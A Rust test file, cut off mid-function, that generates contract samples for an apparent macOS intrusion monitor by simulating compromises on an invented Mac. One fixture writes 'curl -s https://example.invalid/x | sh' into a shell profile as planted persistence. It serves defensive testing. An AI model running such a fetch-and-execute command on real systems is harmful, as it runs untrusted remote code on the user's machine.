//! Real answers of the core for a client of the contract to test its decoding on: a status and a
//! `Finding` of every kind of evidence the core can emit, made by the real binary on an invented
//! Mac, with values of real magnitude (times in seconds and in microseconds since the epoch, pids,
//! digests). A client that reads a field with a kind other than its schema's fails on them, as it
//! would on a person's Mac.
//!
//! The answers are committed in `contract/samples/`, with the invented Mac's folder written as
//! `/Users/example`. This test makes them again and fails when what is committed no longer has
//! the shape they have now; to write them again: `IMMUNITY_WRITE_CONTRACT_SAMPLES=1 cargo test
//! --test contract_samples`.

mod common;

use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{SystemTime, UNIX_EPOCH};

const SCRIPTS: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/scripts/event-level");
const PLIST: &str = "Library/LaunchDaemons/ai.nuanu.immunity.core.eslogger.plist";
const TIDY: &str = "Library/LaunchDaemons/ai.nuanu.immunity.core.event-tidy.plist";
const LOG: &str = "Library/Application Support/ai.nuanu.immunity.core/event-level/log";
const COLLECTS: &str = "Library/Application Support/ai.nuanu.immunity.core/event-level/collects";
/// Where the samples are committed, from the repository.
const OUT: &str = "contract/samples";
/// Every kind of evidence the core can emit, by its key in `Evidence`, a proxy's apart.
const KINDS: [&str; 9] = [
    "place_changed",
    "place_changed-proxy",
    "changed_in_place",
    "indicator_matched",
    "detached_process",
    "vulnerable_package",
    "published_rule_matched",
    "verdict_given",
    "account_changed",
];

struct Mac(PathBuf);

impl Mac {
    fn new() -> Mac {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        // The clock alone can give two tests of this file the same folder: they start together.
        static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let root = std::env::temp_dir().join(format!("immunity-contract-samples-{nanos}-{n}"));
        for dir in ["home", "system", "empty"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        Mac(std::fs::canonicalize(root).unwrap())
    }

    fn put(&self, rel: &str, text: &str) {
        let path = self.0.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn append(&self, rel: &str, text: &str) {
        std::fs::File::options()
            .append(true)
            .open(self.0.join(rel))
            .unwrap()
            .write_all(text.as_bytes())
            .unwrap();
    }

    fn command(&self, args: &[&str]) -> Command {
        let mut c = Command::new(env!("CARGO_BIN_EXE_immunity"));
        c.env("HOME", self.0.join("home"))
            .env("PATH", "/usr/bin:/bin")
            .current_dir(&self.0)
            .args(common::rooted(args, &self.0.join("system")))
            .arg("--store")
            .arg(self.0.join("store.db"));
        if common::reads_one_finding(args) {
            c.arg("--system-root").arg(self.0.join("system"));
        }
        c
    }

    fn run(&self) {
        let p = |rel: &str| self.0.join(rel);
        // The Mac's own stand-in for `dscl` once a test wrote one, else the shared one.
        let dscl = match p("dscl").exists() {
            true => p("dscl"),
            false => PathBuf::from(common::DSCL),
        };
        let out = common::check(env!("CARGO_BIN_EXE_immunity"), &self.0)
            .arg("--dscl")
            .arg(dscl)
            .arg("--osv-npm-input")
            .arg(p("npm.zip"))
            .arg("--checkouts-root")
            .arg(p("home"))
            .arg("--sessions-root")
            .arg(p("empty"))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    /// A command's answer as JSON.
    fn json(&self, args: &[&str]) -> Value {
        let out = self.command(args).arg("--json").output().unwrap();
        assert!(
            out.status.success(),
            "{args:?}: {}",
            String::from_utf8_lossy(&out.stdout)
        );
        serde_json::from_slice(&out.stdout).unwrap()
    }

    fn verdict(&self, verdict: &Value) {
        let mut child = self
            .command(&["verdict", "--json"])
            .arg("--system-root")
            .arg(self.0.join("system"))
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        child
            .stdin
            .take()
            .unwrap()
            .write_all(verdict.to_string().as_bytes())
            .unwrap();
        let out = child.wait_with_output().unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stdout)
        );
    }

    /// Text with the invented Mac's folder written as `/Users/example`.
    fn plain(&self, v: &Value) -> Value {
        let text = v
            .to_string()
            .replace(self.0.to_str().unwrap(), "/Users/example");
        serde_json::from_str(&text).unwrap()
    }
}

impl Drop for Mac {
    fn drop(&mut self) {
        common::remove(&self.0);
    }
}

/// An `exec` line of eslogger as the collector keeps it: `dd` padding a binary, which Binary
/// Padding - MacOS matches.
fn padding(seq: u64) -> String {
    format!(
        r#"{{"schema_version":1,"version":10,"seq_num":{seq},"global_seq_num":{seq},"time":"2026-10-04T00:00:02.000002Z","process":{{"executable":{{"path":"/bin/sh"}}}},"event":{{"exec":{{"args":["dd","if=/dev/zero","bs=1","count=1"],"cwd":{{"path":"/Users/example/dev/site"}},"target":{{"executable":{{"path":"/bin/dd"}},"audit_token":{{"pid":402,"euid":501}},"ppid":401,"signing_id":"com.apple.dd","team_id":null,"is_platform_binary":true}}}}}}}}"#
    ) + "\n"
}

/// A file event of the collector: `node`, signed by a team, creating the file at `path`, now.
fn created(path: &Path) -> String {
    let out = Command::new("/bin/date")
        .args(["-u", "+%Y-%m-%dT%H:%M:%S.000001Z"])
        .output()
        .unwrap();
    let now = String::from_utf8(out.stdout).unwrap().trim().to_string();
    format!(
        r#"{{"schema_version":1,"version":10,"seq_num":1,"global_seq_num":3,"time":"{now}","process":{{"executable":{{"path":"/opt/homebrew/bin/node"}},"signing_id":"com.example.node","team_id":"ABCDE12345","is_platform_binary":false,"codesigning_flags":570522385}},"event":{{"create":{{"destination":"{}"}}}}}}"#,
        path.display()
    ) + "\n"
}

/// A password given on a command line, as a flag's value: the core cuts it wherever it keeps or
/// prints it. Made from parts, so no literal here looks like one.
fn password() -> String {
    ["invented", "-pass", "-word"].concat()
}

/// The same start of `dd`, with a password beside the padding: what the rule matches stays, and
/// the evidence holds the password cut, with its `cuts`.
fn padding_with_a_secret(seq: u64) -> String {
    padding(seq).replace(
        r#""count=1"]"#,
        &format!(r#""count=1","--password={}"]"#, password()),
    )
}

/// One reading of this user's processes at `at`: a detached `node` given code on its command
/// line, its start in microseconds since the epoch as a real reading gives it, and a `node` an
/// application started connected to a listed address.
fn processes(at: i64, start: i64) -> Value {
    json!({
        "at": at,
        "processes": [
            {"pid": 500, "start": start - 5_000_000, "parent": 1,
             "executable": "/Applications/Tool.app/Contents/MacOS/Tool", "name": "Tool",
             "terminal": false, "args": ["Tool"]},
            {"pid": 4242, "start": start, "parent": 1, "executable": "/opt/tools/bin/node",
             "name": "node", "terminal": false, "args": ["node", "-e", "console.log(1)"],
             "working_directory": "/Users/example/dev/tool",
             "group_leader": {"pid": 500,
                              "executable": "/Applications/Tool.app/Contents/MacOS/Tool"}},
            {"pid": 4300, "start": start, "parent": 500, "executable": "/opt/tools/bin/node",
             "name": "node", "terminal": false, "args": ["node", "server.js"]},
        ],
        "connections": [{"pid": 4300, "start": start, "transport": "tcp",
                         "address": "203.0.113.7", "port": 443}],
        "other_users": [], "unreadable": 0, "ended": 0,
        "sockets_unreadable": 0,
    })
}

/// The kind of a finding's evidence: its one key, with `-proxy` for a place that is a proxy.
fn kind(finding: &Value) -> String {
    if finding["evidence"]["place_changed"]["proxy"].is_object() {
        return "place_changed-proxy".to_string();
    }
    finding["evidence"]
        .as_object()
        .and_then(|o| o.keys().next().cloned())
        .unwrap_or_default()
}

/// Every path of a value with the type at it; a list's entries share one path.
fn shape(v: &Value, at: &str, out: &mut BTreeMap<String, &'static str>) {
    let t = match v {
        Value::Null => "null",
        Value::Bool(_) => "bool",
        Value::Number(_) => "number",
        Value::String(_) => "string",
        Value::Array(a) => {
            a.iter().for_each(|x| shape(x, &format!("{at}[]"), out));
            "array"
        }
        Value::Object(o) => {
            o.iter()
                .for_each(|(k, x)| shape(x, &format!("{at}.{k}"), out));
            "object"
        }
    };
    out.insert(at.to_string(), t);
}

/// The invented Mac before its first check: a shell profile, a project with a lockfile, a keg,
/// the archive of npm records with a malicious package's record, and the event level installed
/// with one program start in its log. Returns the log's path, from the Mac's folder.
fn prepare(mac: &Mac) -> String {
    mac.put("home/.zshrc", "export INVENTED=1\n");
    mac.put("home/dev/shop/.git/HEAD", "ref: refs/heads/main\n");
    mac.put(
        "home/dev/shop/package-lock.json",
        r#"{"lockfileVersion": 3, "packages": {"": {"name": "shop"}, "node_modules/ansi-regex": {"version": "6.2.1", "resolved": "https://registry.npmjs.org/ansi-regex/-/ansi-regex-6.2.1.tgz"}}}"#,
    );
    mac.put(
        "system/opt/homebrew/Cellar/tool/1.0/bin/tool",
        "#!/bin/sh\n",
    );
    mac.put("brew.json", r#"{"formulae": [], "casks": []}"#);
    mac.put("indicators.json", "[]");
    // The archive of npm records, with a malicious package's record, as OSV serves it.
    let record = std::fs::read(
        Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/osv/npm/MAL-2025-46966.json"),
    )
    .unwrap();
    mac.put(
        "npm-src/MAL-2025-46966.json",
        &String::from_utf8(record).unwrap(),
    );
    let zipped = Command::new("/usr/bin/bsdtar")
        .args(["-c", "--format", "zip", "-f"])
        .arg(mac.0.join("npm.zip"))
        .arg("-C")
        .arg(mac.0.join("npm-src"))
        .arg("MAL-2025-46966.json")
        .status()
        .unwrap();
    assert!(zipped.success());
    // The event level, installed.
    let system = mac.0.join("system");
    std::fs::create_dir_all(system.join(LOG)).unwrap();
    std::fs::create_dir_all(system.join(PLIST).parent().unwrap()).unwrap();
    std::fs::copy(
        Path::new(SCRIPTS).join("ai.nuanu.immunity.core.event-filter.plist"),
        system
            .join(PLIST)
            .with_file_name("ai.nuanu.immunity.core.event-filter.plist"),
    )
    .unwrap();
    std::fs::copy(
        Path::new(SCRIPTS).join("ai.nuanu.immunity.core.eslogger.plist"),
        system.join(PLIST),
    )
    .unwrap();
    std::fs::copy(
        Path::new(SCRIPTS).join("ai.nuanu.immunity.core.event-tidy.plist"),
        system.join(TIDY),
    )
    .unwrap();
    // Every kind recorded, as Immunity Events records them.
    std::fs::write(system.join(COLLECTS), common::cached_collects()).unwrap();
    let log = format!("system/{LOG}/exec-20261004T00.jsonl");
    mac.put(&log, &padding(1));
    log
}

/// The answers, written to `OUT` when asked, and otherwise checked against what is committed
/// there: each must still have the shape it has now.
fn committed(answers: &BTreeMap<String, Value>) {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join(OUT);
    if std::env::var_os("IMMUNITY_WRITE_CONTRACT_SAMPLES").is_some() {
        std::fs::create_dir_all(&dir).unwrap();
        for (name, v) in answers {
            let text = serde_json::to_string_pretty(v).unwrap() + "\n";
            std::fs::write(dir.join(name), text).unwrap();
        }
    }
    for (name, v) in answers {
        let committed: Value = serde_json::from_slice(
            &std::fs::read(dir.join(name)).unwrap_or_else(|_| panic!("{name} is not committed")),
        )
        .unwrap();
        let (mut now, mut then) = (BTreeMap::new(), BTreeMap::new());
        shape(v, "", &mut now);
        shape(&committed, "", &mut then);
        assert_eq!(
            now, then,
            "{name}: the committed sample no longer has this shape; write them again"
        );
    }
}

/// An invented Mac with a finding of every kind of evidence, and its status before the last check.
fn every_kind() -> (Mac, Value) {
    let mac = Mac::new();
    // The first check: the baseline.
    let log = prepare(&mac);
    let network = "system/Library/Preferences/SystemConfiguration/preferences.plist";
    mac.put(network, &common::network_settings(0));
    mac.run();

    // What happens after it: a shell profile changed into one an indicator names, code appended
    // to a keg at the same version, a start of `dd` padding a binary.
    mac.put(
        "home/.zshrc",
        "export INVENTED=2\ncurl -s https://example.invalid/x | sh\n",
    );
    let digest = Command::new("/usr/bin/shasum")
        .args(["-a", "256"])
        .arg(mac.0.join("home/.zshrc"))
        .output()
        .unwrap();
    let digest = String::from_utf8(digest.stdout).unwrap();
    let digest = digest.split(' ').next().unwrap();
    mac.put(
        "indicators.json",
        &json!([{"kind": "file:hashes.'SHA-256'", "value": digest, "note_text": "invented"},
                {"kind": "ipv4-addr:value", "value": "203.0.113.7"}])
        .to_string(),
    );
    mac.append("system/opt/homebrew/Cellar/tool/1.0/bin/tool", "steal\n");
    // A file a program created in the keg, which the log records.
    let added = "system/opt/homebrew/Cellar/tool/1.0/lib/added.js";
    mac.put(added, "steal();\n");
    mac.append(&log, &padding_with_a_secret(2));
    mac.append(&log, &created(&mac.0.join(added)));
    // A new account, which the shared stand-in for `dscl` lists after its own.
    let account = "<dict><key>dsAttrTypeStandard:RecordName</key><array><string>example-new</string></array><key>dsAttrTypeStandard:UniqueID</key><array><string>503</string></array></dict>";
    mac.put(
        "dscl",
        &format!(
            "#!/bin/sh
case \"$*\" in
*-readall*) {} \"$@\" | /usr/bin/sed 's#^</array>#{account}</array>#' ;;
*) exec {} \"$@\" ;;
esac
",
            common::DSCL,
            common::DSCL
        ),
    );
    mode(&mac, "dscl", 0o755);
    // A web proxy turned on.
    mac.put(network, &common::network_settings(1));
    mac.run();
    // Two samples a minute apart see a detached `node` given code, whose ancestor is in the log
    // that `immunity finding <id>` reads.
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    let start_sec = now - 3600;
    let start = start_sec * 1_000_000 + 123_456;
    let start_iso = {
        let out = Command::new("/bin/date")
            .args(["-u", "-r", &start_sec.to_string(), "+%Y-%m-%dT%H:%M:%S"])
            .output()
            .unwrap();
        format!("{}.123456Z", String::from_utf8(out.stdout).unwrap().trim())
    };
    let ancestor_log = format!("system/{LOG}/exec-20261004T010000-20261004T010000.jsonl");
    mac.put(
        &ancestor_log,
        &format!(
            concat!(
                r#"{{"schema_version":1,"version":10,"seq_num":1,"global_seq_num":1,"time":"{t}","process":{{"executable":{{"path":"/Applications/Tool.app/Contents/MacOS/Tool"}},"audit_token":{{"pid":400,"pidversion":99,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["-zsh","-c","node"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/bin/zsh"}},"audit_token":{{"pid":400,"euid":501,"pidversion":100}},"start_time":"{t}","parent_audit_token":{{"pid":1,"pidversion":1}},"responsible_audit_token":null,"ppid":1,"signing_id":"com.apple.zsh","team_id":null,"is_platform_binary":true,"codesigning_flags":570522304}}}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"version":10,"seq_num":2,"global_seq_num":2,"time":"{t}","process":{{"executable":{{"path":"/bin/zsh"}},"audit_token":{{"pid":4242,"pidversion":101,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["node","-e","console.log(1)"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/opt/tools/bin/node"}},"audit_token":{{"pid":4242,"euid":501,"pidversion":102}},"start_time":"{t}","parent_audit_token":{{"pid":400,"pidversion":100}},"responsible_audit_token":null,"ppid":400,"signing_id":"com.example.node","team_id":null,"is_platform_binary":false,"codesigning_flags":570522304}}}}}}}}"#,
                "\n"
            ),
            t = start_iso
        ),
    );
    for at in [now - 130, now - 60] {
        let input = mac.0.join(format!("reading-{at}.json"));
        std::fs::write(&input, processes(at, start).to_string()).unwrap();
        mac.json(&["sample", "--sample-input", input.to_str().unwrap()]);
    }
    // The responder finds the malicious package suspicious.
    let findings = mac.json(&["findings"]);
    let store = findings["store_id"].as_str().unwrap().to_string();
    let package = findings["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["kind"].as_str().unwrap_or_default().contains("package"))
        .unwrap_or_else(|| panic!("{findings:#}"))["finding"]["id"]
        .as_str()
        .unwrap()
        .to_string();
    mac.verdict(&json!({
        "format": 1, "store_id": store, "finding": {"id": package}, "kind": "suspicious",
        "reason_text": format!(
            "invented: the package was published by an account taken over; it ran tool --password={}",
            password()
        ),
        "case_text": "case-samples", "severity": "critical", "confidence": "high",
    }));
    // An agent answers the detached process with a reason that holds a password.
    let detached = findings["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| {
            f["finding"]["rule"]
                .as_str()
                .unwrap_or_default()
                .contains("detached")
        })
        .unwrap_or_else(|| panic!("{findings:#}"))["finding"]["id"]
        .as_str()
        .unwrap()
        .to_string();
    let reason = format!(
        "invented: my own tool, started as tool --password={}",
        password()
    );
    let seq = mac.json(&["finding", &detached])["journal_seq"].to_string();
    mac.json(&[
        "finding",
        &detached,
        "expected",
        "--reason",
        &reason,
        "--via",
        "agent",
        "--journal-seq",
        &seq,
    ]);

    // `status.json` is the case with no watcher, so that a client has its conditions to draw: no
    // rule watches, and none is named in `not_watching`.
    let status = mac.json(&["status"]);
    // An app that registered a background helper of its own, as macOS gave it.
    let items = include_str!("../rules/immunity/launch_item_registered.fires.jsonl");
    mac.append(&log, &format!("{}\n", items.lines().nth(1).unwrap()));
    // And sign-ins over SSH, one accepted and one refused.
    let accepted = include_str!("../rules/immunity/ssh_sign_in_accepted.fires.jsonl");
    mac.append(&log, &format!("{}\n", accepted.lines().next().unwrap()));
    let refused = include_str!("../rules/immunity/ssh_sign_in_refused.fires.jsonl");
    mac.append(&log, refused);
    mac.run();
    (mac, status)
}

#[test]
fn a_check_that_finds_nothing_new_leaves_every_finding_of_every_kind_the_tag_it_had() {
    let (mac, _) = every_kind();
    let tags = || -> BTreeMap<String, Value> {
        let whole = mac.json(&["findings", "--full"])["whole"].clone();
        (whole.as_array().unwrap().iter())
            .map(|f| {
                (
                    format!("{} {}", kind(f), f["finding"]["id"]),
                    f["shown_tag"].clone(),
                )
            })
            .collect()
    };
    let before = tags();
    for k in KINDS {
        assert!(
            before.keys().any(|of| of.starts_with(&format!("{k} "))),
            "{k}"
        );
    }
    common::next_second();
    mac.run();
    assert_eq!(tags(), before);
}

#[test]
fn a_client_reads_real_answers_of_every_kind_of_evidence_with_values_of_real_size() {
    let (mac, status) = every_kind();
    // The answers: the status, and each finding whole, one of each kind of evidence.
    let mut answers: BTreeMap<String, Value> = BTreeMap::new();
    for f in mac.json(&["findings", "--all"])["findings"]
        .as_array()
        .unwrap()
    {
        let one = mac.json(&["finding", f["finding"]["id"].as_str().unwrap()]);
        // Of a kind, the first, or one that holds the events a rule matched, or the process of
        // a connection, over one that holds none.
        let events = |v: &Value| {
            v["evidence"]["published_rule_matched"]["events"]
                .as_array()
                .is_some_and(|e| !e.is_empty())
                || v["evidence"]["indicator_matched"]["process"].is_object()
        };
        let event = &one["evidence"]["published_rule_matched"]["events"][0];
        let name = match &event["ssh_sign_in"]["accepted"] {
            Value::Bool(true) => "finding-ssh_sign_in_accepted.json".to_string(),
            Value::Bool(false) => "finding-ssh_sign_in_refused.json".to_string(),
            _ if event["file_event"]["launch_item"].is_object() => {
                "finding-launch_item.json".to_string()
            }
            _ => format!("finding-{}.json", kind(&one)),
        };
        if answers
            .get(&name)
            .is_none_or(|had| !events(had) && events(&one))
        {
            answers.insert(name, mac.plain(&one));
        }
    }
    let found: Vec<String> = KINDS
        .iter()
        .filter(|k| !answers.contains_key(&format!("finding-{k}.json")))
        .map(|k| k.to_string())
        .collect();
    assert!(
        found.is_empty(),
        "no finding of {found:?}: {:?}",
        answers.keys()
    );
    for own in ["launch_item", "ssh_sign_in_accepted", "ssh_sign_in_refused"] {
        assert!(
            answers.contains_key(&format!("finding-{own}.json")),
            "{own}"
        );
    }
    // The password is in no answer; each place it was is cut, and listed as cut.
    for (name, v) in &answers {
        assert!(!v.to_string().contains(&password()), "{name}");
    }
    assert!(!status.to_string().contains(&password()));
    let start = &answers["finding-published_rule_matched.json"]["evidence"]["published_rule_matched"]
        ["events"][0]["program_start"];
    assert_eq!(start["cuts"][0]["kind"], "immunity:flag-value", "{start:#}");
    let given = &answers["finding-verdict_given.json"]["verdicts"]["listed"][0];
    assert_eq!(
        given["reason_cuts"][0]["kind"], "immunity:flag-value",
        "{given:#}"
    );
    let answered = &answers["finding-detached_process.json"]["answer"];
    assert_eq!(
        answered["reason_cuts"][0]["kind"], "immunity:flag-value",
        "{answered:#}"
    );
    // Values of real size: a start in microseconds since the epoch.
    let micros = &answers["finding-detached_process.json"]["evidence"]["detached_process"];
    assert!(micros["start_micros"].as_i64().unwrap() > 1_000_000_000_000_000);
    answers.insert("status.json".to_string(), mac.plain(&status));
    committed(&answers);
}

/// A file's permissions, as `chmod` sets them.
fn mode(mac: &Mac, rel: &str, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(mac.0.join(rel), std::fs::Permissions::from_mode(mode)).unwrap();
}

/// What a person's Mac shows a client after some weeks: every kind of place Immunity Core watches,
/// counts of up to seven digits, two findings, one of them a place read for the first time, two
/// causes the person can fix with four things each, one of them long, and causes of this Mac
/// nothing can fix. The real binary makes what an invented store can show: the findings, the
/// files their permissions keep closed, the causes nothing can fix. What a store this small
/// cannot reach is put in after, each part said below, in the core's own words.
#[test]
fn a_client_has_a_status_of_real_size_to_be_drawn_from() {
    let mac = Mac::new();
    let log = prepare(&mac);
    // Watched files their permissions keep closed, one of them with a long name; and the SSH
    // file closed at the first check only, which the second then reads for the first time.
    let closed = [
        "home/.zprofile",
        "home/.bash_profile",
        "home/.ssh/authorized_keys",
        "home/Library/LaunchAgents/com.example.an-invented-updater-with-a-long-name-that-runs-at-every-login-and-checks-for-new-versions.plist",
    ];
    for rel in closed {
        mac.put(rel, "invented\n");
        mode(&mac, rel, 0o000);
    }
    mac.put("home/.ssh/config", "Host build-box\n  User example\n");
    mode(&mac, "home/.ssh/config", 0o000);
    mac.run();
    mode(&mac, "home/.ssh/config", 0o644);
    mac.put("home/.zshrc", "export INVENTED=2\n");
    mac.append(&log, &padding(2));
    mac.run();
    // `status-real-size.json` is the case with a watcher that reads the event log, so that a client
    // has the rules that watch and the entries of `not_watching` to draw.
    let watcher = common::hold_as_watcher(&mac.0, &mac.0.join("system"));
    let mut status = mac.plain(&mac.json(&["status"]));
    common::release(watcher);
    // Open again what is kept closed, so the folder can be removed.
    for rel in closed {
        mode(&mac, rel, 0o644);
    }

    // What the binary made: a place read for the first time among what needs a look, and the
    // closed files as one cause the person can fix, with four of them.
    let items = status["needs_a_look"]["items"].as_array().unwrap().clone();
    let first_read = items
        .iter()
        .find(|i| i["change"] == "first_read")
        .unwrap_or_else(|| panic!("no place read for the first time: {items:#?}"))
        .clone();
    let changed = items
        .iter()
        .find(|i| i["change"] == "changed")
        .unwrap_or_else(|| panic!("no change: {items:#?}"))
        .clone();
    let not_covered = status["not_covered"].as_array().unwrap().clone();
    let permitted = not_covered
        .iter()
        .find(|u| u["id"] == "not-permitted")
        .unwrap_or_else(|| panic!("no closed files: {not_covered:#?}"));
    assert!(
        permitted["examples_text"].as_array().unwrap().len() >= 3,
        "{permitted:#}"
    );

    // Two findings: the place read for the first time and the change.
    let urgent = [&first_read, &changed]
        .iter()
        .filter(|i| i["finding"]["finding"]["urgent"] == true)
        .count();
    status["needs_a_look"] = json!({
        "items": [changed, first_read],
        "total": 2,
        "urgent_total": urgent,
        "grouped_total": 2,
        "urgent_grouped_total": urgent,
        "judged_harmless_total": 0,
    });
    // Every kind of place Immunity Core watches, with a watcher running, in the core's words (the table
    // in `src/covered.rs` and the rows of `src/autorun.rs`), each found in the binary; counts of
    // real size, up to seven digits, invented.
    let kinds: [(&str, u64, &str); 21] = [
        ("startup items", 14, "live"),
        ("login and logout hooks", 1, "live"),
        ("shell startup files", 6, "live"),
        ("SSH files", 4, "live"),
        ("login and password modules", 23, "live"),
        ("sudo policy files", 2, "live"),
        ("remote access settings", 3, "live"),
        ("proxy settings", 1, "live"),
        ("cron tables", 1, "hourly"),
        ("trusted certificates", 2, "hourly"),
        ("git hooks in projects", 412, "live"),
        (
            "programs and tools a project tells your coding agent to run",
            31,
            "live",
        ),
        (
            "programs and tools your coding agents are set to run",
            9,
            "live",
        ),
        (
            "programs and commands a project sets an editor to run",
            58,
            "live",
        ),
        ("running programs and their connections", 612, "sampled"),
        ("events", 4_812_337, "events"),
        ("applications", 214, "hourly"),
        ("Homebrew packages", 1_396, "hourly"),
        ("npm packages", 18_204, "hourly"),
        ("app code kept outside the app", 57, "hourly"),
        ("packages your projects depend on", 104_918, "hourly"),
    ];
    let binary = std::fs::read(env!("CARGO_BIN_EXE_immunity")).unwrap();
    for (what, _, _) in kinds {
        assert!(
            binary.windows(what.len()).any(|w| w == what.as_bytes()),
            "the binary does not name {what:?}"
        );
    }
    status["this_mac"]["live"] = json!(true);
    status["this_mac"]["watched"] = kinds
        .iter()
        .map(|(what, count, how)| json!({"what": what, "count": count, "how": how}))
        .collect();
    status["event_level"]["program_starts"]["last_day"] = json!(4_812_337);
    // Four servers that could not be opened, as the core words the cause and gives its examples:
    // the first three (`EXAMPLES`), each the server's name alone in `examples_text` and, beside
    // it in `examples`, what the source said; the first is long.
    let said = [
        (
            "staging-db",
            "ssh exited with 255 (kex_exchange_identification: read: Connection reset by peer; the server closed the connection before the key exchange)",
        ),
        (
            "build-box",
            "ssh: connect to host build-box port 22: Operation timed out",
        ),
        (
            "backup-01",
            "ssh: Could not resolve hostname backup-01: nodename nor servname provided, or not known",
        ),
    ];
    let names: Vec<&str> = said.iter().map(|(name, _)| *name).collect();
    let examples: Vec<Value> = said
        .iter()
        .map(|(name, reason)| json!({"name_text": name, "reason_text": reason}))
        .collect();
    let servers = json!({
        "id": "servers-not-opened", "who": "you", "scope": "servers",
        "kind": "servers that could not be opened",
        "title": "4 servers could not be opened at the last server check.",
        "meaning": "A server that refuses or does not answer cannot be checked; the reason is listed with each one.",
        "advice": "If you still use them, check that you can log in to them yourself and run the server check again. If one is no longer yours, mark it as retired.",
        "count": 4, "since_at": status["answered_at"], "value_text": null,
        "examples_text": names, "examples": examples, "holds_on": "this_mac",
        "class": "failed", "fault": true,
    });
    let mut causes = vec![servers];
    causes.extend(not_covered);
    status["not_covered"] = json!(causes);
    committed(&BTreeMap::from([(
        "status-real-size.json".to_string(),
        status,
    )]));
}

#[test]
fn a_client_reads_a_process_history_sample_with_values_of_real_size() {
    let mac = Mac::new();
    let system = mac.0.join("system");
    std::fs::create_dir_all(system.join(LOG)).unwrap();
    std::fs::create_dir_all(system.join(PLIST).parent().unwrap()).unwrap();
    std::fs::copy(
        Path::new(SCRIPTS).join("ai.nuanu.immunity.core.event-filter.plist"),
        system
            .join(PLIST)
            .with_file_name("ai.nuanu.immunity.core.event-filter.plist"),
    )
    .unwrap();
    std::fs::copy(
        Path::new(SCRIPTS).join("ai.nuanu.immunity.core.eslogger.plist"),
        system.join(PLIST),
    )
    .unwrap();
    // Every kind recorded, as Immunity Events records them.
    std::fs::write(system.join(COLLECTS), common::cached_collects()).unwrap();
    let start_iso = "2026-10-04T01:00:01.123456Z";
    let start_micros = "1791075601123456";
    let history_log = format!("system/{LOG}/exec-20261004T010000-20261004T010000.jsonl");
    mac.put(
        &history_log,
        &format!(
            concat!(
                r#"{{"schema_version":1,"event":{{"connections":{{"at":1791075600,"attached":true}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"version":10,"seq_num":0,"global_seq_num":0,"time":"{t}","process":{{"executable":{{"path":"/Applications/Tool.app/Contents/MacOS/Tool"}},"audit_token":{{"pid":400,"pidversion":98,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["Tool"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/Applications/Tool.app/Contents/MacOS/Tool"}},"audit_token":{{"pid":400,"euid":501,"pidversion":99}},"start_time":"{t}","parent_audit_token":{{"pid":1,"pidversion":1}},"responsible_audit_token":null,"ppid":1,"signing_id":"com.example.tool","team_id":null,"is_platform_binary":false,"codesigning_flags":570522304}}}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"version":10,"seq_num":1,"global_seq_num":1,"time":"{t}","process":{{"executable":{{"path":"/Applications/Tool.app/Contents/MacOS/Tool"}},"audit_token":{{"pid":400,"pidversion":99,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["-zsh","-c","node"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/bin/zsh"}},"audit_token":{{"pid":400,"euid":501,"pidversion":100}},"start_time":"{t}","parent_audit_token":{{"pid":1,"pidversion":1}},"responsible_audit_token":null,"ppid":1,"signing_id":"com.apple.zsh","team_id":null,"is_platform_binary":true,"codesigning_flags":570522304}}}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"version":10,"seq_num":2,"global_seq_num":2,"time":"{t}","process":{{"executable":{{"path":"/bin/zsh"}},"audit_token":{{"pid":4242,"pidversion":101,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["node","-e","console.log(1)"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/opt/tools/bin/node"}},"audit_token":{{"pid":4242,"euid":501,"pidversion":102}},"start_time":"{t}","parent_audit_token":{{"pid":400,"pidversion":100}},"responsible_audit_token":null,"ppid":400,"signing_id":"com.example.node","team_id":null,"is_platform_binary":false,"codesigning_flags":570522304}}}}}}}}"#,
                "\n",
